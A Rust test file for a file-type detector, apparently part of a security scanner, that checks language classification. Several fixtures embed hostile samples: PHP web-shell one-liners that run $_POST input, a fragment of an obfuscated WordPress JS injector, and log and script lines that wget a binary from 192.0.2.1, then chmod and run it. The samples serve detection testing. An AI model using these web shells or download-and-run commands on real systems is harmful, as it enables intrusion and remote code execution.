        scored_type(&Sniff::new(Path::new("fa-solid-700.ttf"), &data)),
        Some(FileType::JavaScript)
    );
}

#[test]
fn tail_does_not_type_prose_with_a_code_footer() {
    let mut data = b"The quick brown fox jumps over the lazy dog. ".repeat(300);
    data.extend_from_slice(b"\nvar x = 1;\n");
    assert_ne!(detect_from_content(&data), Some(FileType::JavaScript));
}

#[test]
fn kotlin_heuristic() {
    let data = b"
package com.airbnb.lottie.baselineprofile

import androidx.benchmark.macro.junit4.BaselineProfileRule
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.filters.LargeTest
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith

/**
 * You can run the generator with the Generate Baseline Profile gradle task.
 * ```
 * ./gradlew :lottie(-compose):generateReleaseBaselineProfile -Pandroid.testInstrumentationRunnerArguments.androidx.benchmark.enabledRules=BaselineProfile
 * ```
 *
 * After you run the generator, you can verify the improvements running the [StartupBenchmarks] benchmark.
 **/
@RunWith(AndroidJUnit4::class)
@LargeTest
class BaselineProfileGenerator {

    @get:Rule
    val rule = BaselineProfileRule()

    @Test
    fun generate() {
        rule.collect(\"com.airbnb.lottie.benchmark.app\") {
            pressHome()
            startActivityAndWait()
        }
    }
}
";
    assert_eq!(detect_from_content(data), Some(FileType::Kotlin));
}

#[test]
fn prose_with_package_word_is_not_kotlin() {
    // Texinfo/prose that line-wraps to "package for creating scripts"
    // (GNU Autoconf manual) must not be mistaken for Kotlin via a bare
    // `package ` substring. With no second Kotlin token it stays below
    // threshold.
    let data = b"This is ./autoconf.info, produced by makeinfo version 4.8 from\n\
./autoconf.texi.  This manual is for GNU Autoconf, a\n\
package for creating scripts to configure source code packages.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn apt_translation_catalogue_is_not_kotlin() {
    // /var/lib/apt/lists/*_i18n_Translation-en: deb822 stanzas whose folded
    // continuations are English package descriptions. Six occurrences of
    // "package " in the first 4 KB scored Kotlin 30 against a threshold of
    // 10, so 32 MB of prose was parsed as Kotlin and the JVM credential
    // rules fired on it (`id_rsa`, /etc/shadow and crontab lines all appear
    // in the descriptions of openssh-client, passwd and cron).
    let data = b"Package: 0ad-data\n\
Description-md5: 26581e685027d5ae84824362a4ba59ee\n\
Description-en: Real-time strategy game of ancient warfare (data files)\n\
\x20 0 A.D. is a free, open-source, cross-platform real-time strategy game.\n\
\x20.\n\
\x20This package contains the main data files required by 0 A.D.\n\
\n\
Package: openssh-client\n\
Description-md5: 9d1b1b0e8e2b0e4e0e6a9e4f9c6b5a3d\n\
Description-en: secure shell (SSH) client\n\
\x20This package provides the ssh client and reads ~/.ssh/id_rsa.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn kotlin_package_declaration_is_not_a_deb822_field() {
    // The stanza check must not swallow real Kotlin: `package a.b` has no
    // colon, so the file's first significant line is not a field line.
    let data = b"package com.example.app\n\
\n\
import kotlin.io.println\n\
\n\
suspend fun main() {\n\
    val greeting = \"hi\"\n\
    println(greeting)\n\
}\n";
    assert_eq!(detect_from_content(data), Some(FileType::Kotlin));
}

#[test]
fn var_heavy_obfuscated_js_is_not_kotlin() {
    // Trojanized WordPress JS: a jQuery script with an appended obfuscated
    // injector whose renamed locals use `var` ~14×.
    // `var ` is a JS keyword, not a Kotlin signal — the JS markers
    // (`(function(`, `===`, `window.`) must win, not lose to Kotlin's `var`.
    let data = b"jQuery(function( $ ){ $('.x').click(function(){}); });\n\
if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){\
var P=y[O];return P;};}var ndsw=true,HttpClient=function(){var S=g;};\
var rand=function(){var C=g;};(function(){var Y=g,R=navigator;\
var D=new HttpClient();window['eval'](R);}());}\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn leading_powershell_here_string_does_not_hide_the_language() {
    for quote in ["'", "\""] {
        let source = format!(
            "# asset data\r\n$asset = @{quote}\r\n{}{quote}@\r\nWrite-Host 'ready'\r\nNew-Object IO.MemoryStream\r\n",
            "QUJDREVGRw==\r\n".repeat(2000)
        );
        assert_eq!(
            detect_from_content(source.as_bytes()),
            Some(FileType::PowerShell)
        );
        for name in ["artifact.bin", "artifact", "artifact.dat"] {
            assert_eq!(
                super::super::detect(Path::new(name), source.as_bytes()).map(|d| d.file_type),
                Some(FileType::PowerShell)
            );
        }
    }
}

#[test]
fn here_string_requires_assignment_terminator_and_source_tail() {
    for source in [
        "$x = @'\nAAAA\n'@\njust prose\n",
        "$x = @'\nAAAA\nWrite-Host 'inside the literal'\n",
        "# $x = @'\nAAAA\n'@\nWrite-Host 'quoted example'\n",
        "const x = `\n$x = @'\nAAAA\n'@\nWrite-Host 'quoted code'\n`;\n",
        "$x = @'\nAAAA\n\"@\nWrite-Host 'mismatched terminator'\n",
    ] {
        assert!(
            !leading_powershell_here_string(source.as_bytes()),
            "{source}"
        );
    }
}

#[test]
fn leading_encoded_literal_does_not_hide_following_source() {
    let payload = "QUJDREVGRw".repeat(40000);
    for (source, kind) in [
        (
            format!(
                "local asset = \"{payload}\" local function decode(x) return x end for k,v in ipairs({{}}) do end"
            ),
            FileType::Lua,
        ),
        (
            format!(
                "const asset = \"{payload}\"; const fs = require('fs'); module.exports = function() {{ console.log(asset); }};"
            ),
            FileType::JavaScript,
        ),
    ] {
        assert_eq!(detect_from_content(source.as_bytes()), Some(kind));
    }
    for source in [
        format!("local asset = \"{payload}\" plain explanatory prose"),
        format!("{{\"data\":\"{payload}\",\"example\":\"getmetatable local function ipairs(\"}}"),
        format!("local asset = \"{payload} local function decode(x) return x end"),
    ] {
        assert_eq!(detect_from_content(source.as_bytes()), None);
    }
}

// ── binary guard ──

#[test]
fn dos_com_is_not_clojure() {
    // A kilobyte of x86 with two chance `#'` pairs, which a byte scorer
    // without the binary guard would type as Clojure.
    let mut data = vec![0xBEu8, 0x10, 0x01, 0x8B, 0xFE, 0xB9, 0xD0, 0x01];
    for i in 0..500u32 {
        // Roughly the mix real code has: opcodes, operands and a steady
        // dusting of control bytes.
        data.push((i % 0x1F) as u8);
        data.push(b'A' + (i % 26) as u8);
    }
    data.extend_from_slice(b"#'");
    data.extend_from_slice(b"#'");
    assert_eq!(detect_from_content(&data), None);
}

#[test]
fn real_clojure_still_detected() {
    let src = b"(ns app.core\n  (:require [clojure.string :as str]))\n\n(defn greet [n]\n  (str \"hi \" n))\n";
    assert_eq!(detect_from_content(src), Some(FileType::Clojure));
}

#[test]
fn python_comments_with_clojure_var_quote_tokens_stay_python() {
    // An uploader script comments out lists of tags as `#'exe`, `#'elf`,
    // etc. That Python comment prefix is not Clojure's var-quote reader
    // macro, and must not outweigh strong Python imports and functions.
    let src = b"import os\nimport json\nimport requests\n\ndef submit_samples(auth_key, folder_path):\n    tags = [\n        #'exe', #'elf', #'trojan', #'dropper',\n    ]\n    try:\n        response = requests.post(url, files=tags)\n    except Exception as e:\n        print(e)\n";
    assert_eq!(detect_from_content(src), Some(FileType::Python));
}

#[test]
fn batch_still_detected() {
    let src = b"@echo off\r\nsetlocal\r\nset PATH=%PATH%;C:\\bin\r\necho done\r\n";
    assert_eq!(detect_from_content(src), Some(FileType::Batch));
}

#[test]
fn utf8_source_with_accents_is_not_binary() {
    let src = "(ns café.core)\n(defn saluer [n] (str \"bonjour \" n))\n(defn adieu [n] (str \"au revoir \" n))\n".as_bytes();
    assert_eq!(detect_from_content(src), Some(FileType::Clojure));
}

// ── lowercase batch heuristic ──

/// Batch is case-insensitive and is usually written in lower case, and a
/// script need not open with `@echo off`.
#[test]
fn lowercase_batch_body_is_recognised() {
    let data = b"@ctty nul\nfor %%f in (*.com) do set K=%%f\nattrib +h Y%K%\ngoto end\n:end\n";
    assert_eq!(detect_from_content(data), Some(FileType::Batch));
}

/// `errorlevel` is spelled that way in no other language.
#[test]
fn errorlevel_marks_a_batch_script() {
    let data = b"find \"CW\" <%1 >nul\nif not errorlevel 1 goto c\nren %1 vir.tmp\n";
    assert_eq!(detect_from_content(data), Some(FileType::Batch));
}

/// C's `goto` is deliberately not a batch token, so C source is untouched.
#[test]
fn c_goto_is_not_batch() {
    let data = b"int f(int x){ if(!x) goto done; return 1; done: return 0; }\n";
    assert_ne!(detect_from_content(data), Some(FileType::Batch));
}

// ── decoded text ──

fn utf16(text: &str, little_endian: bool) -> Vec<u8> {
    text.encode_utf16()
        .flat_map(|u| {
            if little_endian {
                u.to_le_bytes()
            } else {
                u.to_be_bytes()
            }
        })
        .collect()
}

#[test]
fn utf16_is_narrowed() {
    let text = "Set x = CreateObject(\"WScript.Shell\") ' caf\u{e9}\r\n".repeat(4);
    let mut le = vec![0xFF, 0xFE];
    le.extend(utf16(&text, true));
    assert_eq!(decoded_text(&le).unwrap().as_ref(), text.as_bytes());
    let mut be = vec![0xFE, 0xFF];
    be.extend(utf16(&text, false));
    assert_eq!(decoded_text(&be).unwrap().as_ref(), text.as_bytes());
    // No mark: the lane of NULs says which order.
    assert_eq!(
        decoded_text(&utf16(&text, true)).unwrap().as_ref(),
        text.as_bytes()
    );
    assert_eq!(
        decoded_text(&utf16(&text, false)).unwrap().as_ref(),
        text.as_bytes()
    );
    // Short text with a mark still decodes.
    let mut short = vec![0xFF, 0xFE];
    short.extend(utf16("MsgBox 1", true));
    assert_eq!(decoded_text(&short).unwrap().as_ref(), b"MsgBox 1");
}

#[test]
fn mark_on_eight_bit_text_is_dropped() {
    let data = b"\xff\xfe&cls\r\nstart \"\" x.exe\r\n\x00";
    assert_eq!(decoded_text(data).unwrap().as_ref(), &data[2..]);
}

#[test]
fn ordinary_bytes_are_left_alone() {
    assert!(decoded_text(b"@echo off\r\n").is_none());
    assert!(decoded_text(&[0u8; 256]).is_none());
}

#[test]
fn java_wildcard_signatures_are_not_php_tags() {
    for signature in [
        b"java.util.List<? extends java.lang.Number>".as_slice(),
        b"java.util.Comparator<? super java.lang.String>",
        b"java.lang.Class<?>",
    ] {
        assert!(!super::has_php_tag(signature));
        assert_ne!(detect_from_content(signature), Some(FileType::Php));
    }
    // The actual API tables repeat these signatures thousands of times.
    let table = b"java.util.List<? extends java.lang.Number>#get(int;)\n".repeat(2000);
    assert_ne!(detect_from_content(&table), Some(FileType::Php));
}

#[test]
fn java_wildcards_do_not_hide_real_php_tags() {
    let mut boundary = b"java.util.List<? extends java.lang.Number>#get(int;)\n".repeat(2000);
    boundary.truncate(super::SCAN_LIMIT * 2 - 2);
    boundary.extend_from_slice(b"<?php system($_POST['code']); ?>");
    assert!(super::has_php_tag(&boundary));
    assert_eq!(detect_from_content(&boundary), Some(FileType::Php));
    for mixed in [
        b"List<? extends Number>\n<?php system($_GET['cmd']); ?>".as_slice(),
        b"Class<?>\n<? $cmd=$_POST['cmd']; system($cmd); ?>",
        b"<? $x=1; ?>\nList<? super Number>",
    ] {
        assert!(super::has_php_tag(mixed));
        assert_eq!(detect_from_content(mixed), Some(FileType::Php));
    }
}

#[test]
fn java_wildcard_does_not_hide_short_php_function_call() {
    // PHP may call a user-defined function named super with whitespace before
    // its parenthesis. A Java wildcard bound must start with a type name.
    for php in [
        b"<? super ($_POST['code']); ?>".as_slice(),
        b"<? super and eval($_POST['code']); ?>",
        b"<? super and[eval($_POST['code'])]; ?>",
        b"<? super and$items[eval($_POST['code'])]; ?>",
    ] {
        assert!(super::has_php_tag(php));
        assert_eq!(detect_from_content(php), Some(FileType::Php));
    }
}

#[test]
fn php_elseif_router_is_not_lua() {
    for newline in ["\n", "\r\n"] {
        let mut source = format!("<?{newline}function detect_browser($ua) {{{newline}");
        source.push_str("if ($ua == 'first') { return 'first'; }\n");
        for _ in 0..12 {
            source.push_str("elseif (eregi('browser', $ua)) { return 'other'; }\n");
        }
        source.push_str("}\n?>\n");
        assert_eq!(detect_from_content(source.as_bytes()), Some(FileType::Php));
    }
}

#[test]
fn lua_elseif_requires_its_then_keyword() {
    let source =
        b"if first then return 1\nelseif second then return 2\nelseif third then return 3\nend\n";
    assert_eq!(detect_from_content(source), Some(FileType::Lua));
}

/// The JavaScript and PHP gates read the same window the scorer read: the
/// body past its leading whitespace. Padding the left margin must not move
/// the gate's window away from the tokens that were scored.
#[test]
fn language_gates_read_the_scored_window_past_leading_padding() {
    let mut js = vec![b' '; 3000];
    for _ in 0..45 {
        js.extend_from_slice(b"console.log('hello world')\n");
    }
    js.extend_from_slice(b"module.exports = { run: main }\n");
    assert_eq!(detect_from_content(&js), Some(FileType::JavaScript));

    let mut php = vec![b' '; 7000];
    for _ in 0..40 {
        php.extend_from_slice(b"echo $_POST['cmd'] . $_GET['x']\n");
    }
    php.extend_from_slice(b"<?php eval($_POST['z']) ?>\n");
    for _ in 0..80 {
        php.extend_from_slice(b"echo $_SERVER['HTTP_HOST']\n");
    }
    assert_eq!(detect_from_content(&php), Some(FileType::Php));
}

#[test]
fn untagged_dollar_variables_do_not_make_jquery_ambiguous() {
    // A jQuery plugin: `$this` / `$select` are PHP-shaped variables, but with
    // no `<?` tag the bytes cannot be PHP and must not crowd out JavaScript.
    let mut src = String::from(
        "/**\n * jQuery Demo Sortable\n * License: GPL\n */\n\n(function ($) {\n    var $this = this.filter('[multiple]');\n    $this.each(function () {\n        var $select = $(this);\n        if (typeof ($select.data('demo')) !== 'object') { return false; }\n        var sorted = JSON.stringify($select.val());\n        if (sorted === '') { window.location.hash = 'x'; }\n        document.getElementById('d').addEventListener('click', function () {});\n    });\n",
    );
    for i in 0..8 {
        src.push_str(&format!(
            "    var $opt{i} = $select.find('option');\n    $this.data('k{i}', $opt{i});\n"
        ));
    }
    src.push_str("})(jQuery);\n");
    assert_eq!(
        detect_from_content(src.as_bytes()),
        Some(FileType::JavaScript)
    );
}

#[test]
fn generated_c_table_with_const_char_pointer_is_not_javascript() {
    // Links' certs.inc: a generated C table with no #include line. `const `
    // alone scored it as JavaScript.
    let inc = b"/* Automatically generated by certs/gen */\n\nstatic_const struct {\n\tint len;\n\tconst char *data;\n} certificates[] = {\n{ 2007, \"0\\202\\007\\3230\\202\\005\\273\" },\n};\n";
    assert_ne!(
        scored_type(&Sniff::new(Path::new("certs.inc"), inc)),
        Some(FileType::JavaScript)
    );
    let js = b"const data = load();\nconst value = data.map(x => x * 2);\nconsole.log(value);\n";
    assert_eq!(
        scored_type(&Sniff::new(Path::new("app.inc"), js)),
        Some(FileType::JavaScript)
    );
}

#[test]
fn quoted_use_strict_directive_is_javascript() {
    // An extensionless JScript stage dropped from a jar resource: the
    // directive, then a string table on one long line.
    let data = b"'use strict';\r\n/** @type {!Array} */\r\nvar _6ivmo2 = [\"use strict\", \"push\", \"shift\"];\r\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
    let dq = b"\"use strict\";\nvar a = [1, 2];\n";
    assert_eq!(detect_from_content(dq), Some(FileType::JavaScript));
    // Perl's bare pragma is unaffected.
    let pl = b"use strict;\nuse warnings;\nmy $x = 1;\n";
    assert_eq!(detect_from_content(pl), Some(FileType::Perl));
}

#[test]
fn identifier_ending_in_var_is_not_javascript() {
    let data = b"Function should return true in found_var if all prerequirements are\n\
met; found_var and config_file are described below.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn wrapped_package_prose_is_not_kotlin() {
    let data = b"Tests do not require compilation as a non binary file can be used for\n\
package content but sometimes an executable has to be created; run\n\
package generators from the command line.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn webpack_chunk_registration_is_javascript() {
    let chunk = b"(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[195,465],{61410:(e,s,_)=>{Promise.resolve().then(_.bind(_,10623))}},e=>{e.O(0,[9207],()=>e(e.s=61410)),_N_E=e.O()}]);";
    assert_eq!(detect_from_content(chunk), Some(FileType::JavaScript));
}

const ATTACK_LOG: &str = concat!(
    "83.97.20.21 - - [12/Jul/2020:06:25:18 +0200] \"GET / HTTP/1.0\" 301 178 \"-\" \"-\"\n",
    "211.147.133.66 - - [12/Jul/2020:06:30:44 +0200] \"GET /i.php?s=shell_exec&c='wget ",
    "http://192.0.2.1/x86 -O t ; chmod 777 t ; ./t ; rm -rf t' HTTP/1.1\" 400 166 \"-\" \"U/2.0\"\n",
);

#[test]
fn access_log_quoting_attack_commands_is_text() {
    assert_eq!(
        detect_from_content(ATTACK_LOG.as_bytes()),
        Some(FileType::Text)
    );
}

#[test]
fn log_records_above_a_script_do_not_hide_it() {
    let script = format!("{ATTACK_LOG}cd /tmp; wget http://192.0.2.1/x86; chmod 777 x86; ./x86\n");
    assert!(!looks_like_access_log(script.as_bytes()));
    assert!(looks_like_access_log(ATTACK_LOG.as_bytes()));
}
